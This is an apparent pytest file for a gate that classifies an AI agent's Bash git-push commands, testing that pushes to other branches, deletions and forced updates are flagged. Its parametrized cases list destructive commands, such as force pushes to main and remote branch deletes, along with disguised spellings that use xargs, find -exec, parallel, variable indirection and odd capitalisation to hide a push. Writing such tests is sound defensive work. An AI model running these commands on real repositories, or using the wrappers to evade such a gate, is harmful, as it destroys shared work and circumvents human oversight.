            f"parallel -j1 git push origin {_OWNED} ::: x",
            f"xargs sh -c 'git push origin {_OWNED}' _",
            f"echo x | xargs -0 /usr/bin/git push origin {_OWNED}",
            rf"find . -name x -exec git push origin {_OWNED} \;",
            f"parallel git push origin {_OWNED} ::: x",
            f"xargs sh -c 'echo;git push origin {_OWNED}' _",
            f'xargs sh -c "cd x && git push origin {_OWNED}"',
            rf"find . -name x -exec sh -c '(git push origin {_OWNED})' \;",
            f"xargs sh -c 'true | git push origin {_OWNED}'",
            f"xargs sh -c 'parallel git push origin {_OWNED} ::: x'",
            f"sh -c 'echo x | xargs git push origin {_OWNED}'",
            f"echo x | XARGS git push origin {_OWNED}",
            f"Parallel git push origin {_OWNED} ::: x",
        ],
    )
    def test_a_program_a_find_xargs_or_parallel_call_may_start_is_never_proven_the_tickets_own(
        self, command: str
    ) -> None:
        action = gated_action("Bash", {"command": command}, _SHIPPING)

        assert action is not None
        assert action.kind is ActionKind.FOREIGN_PUSH


class TestAPushThatRemovesRemoteWork:
    @pytest.mark.parametrize(
        "command",
        [
            "git push origin --delete 12-other",
            "git push origin -d 12-other",
            "git push origin --del 12-other",
            "git push -du origin 12-other",
            "git push origin :12-other",
            "git push origin :main",
            "git push --del origin main",
            "git push --force origin main",
            "git push -fu origin main",
            "git push -uf origin main",
            "git push --force-w origin main",
            "git push origin +HEAD:main",
            "git push --force origin 12-other",
            "git push --mirror",
            "git push --prune origin",
            "git push origin -- :12-other",
            "G=git; $G push origin --delete 12-other",
            "echo 12-other | xargs git push origin --delete",
        ],
    )
    def test_a_delete_or_a_forced_update_in_any_spelling_is_marked(self, command: str) -> None:
        action = gated_action("Bash", {"command": command}, _SHIPPING)

        assert action is not None
        assert action.removes_remote_work

    @pytest.mark.parametrize(
        "command",
        [
            "git push --all origin",
            "git push origin main",
            "git push -u origin 12-other",
            "git push -o ci.skip origin 12-other",
            "git push -oci.skip origin 12-other",
            "git push --follow-tags origin 12-other",
            "git push --dry-run origin 12-other",
            f"find . -name x -exec git push origin {_OWNED} +",
        ],
    )
    def test_a_push_that_neither_deletes_nor_forces_is_not_marked(self, command: str) -> None:
        action = gated_action("Bash", {"command": command}, _SHIPPING)

        assert action is not None
        assert not action.removes_remote_work

    def test_deleting_the_tickets_own_branch_on_origin_is_no_action(self) -> None:
        assert gated_action("Bash", {"command": f"git push origin --delete {_OWNED}"}, _SHIPPING) is None

    def test_the_mark_survives_a_more_severe_action_in_the_same_call(self) -> None:
        command = "git push origin --delete 12-other && glab mr merge 5 -R someone/else"

        action = gated_action("Bash", {"command": command}, _SHIPPING)

        assert action is not None
        assert action.kind is ActionKind.MERGE
        assert action.removes_remote_work


@pytest.mark.parametrize("branch", ["development", "release"])
def test_a_push_to_a_trunk_branch_the_session_owns_is_a_merge(branch: str) -> None:
    owning = replace(_RECORDED, branches={branch}, current_branch=lambda _directory: branch)

    action = gated_action(*_bash(f"git push --force origin {branch}"), owning)

    assert action is not None
    assert action.kind is ActionKind.MERGE
    assert action.removes_remote_work
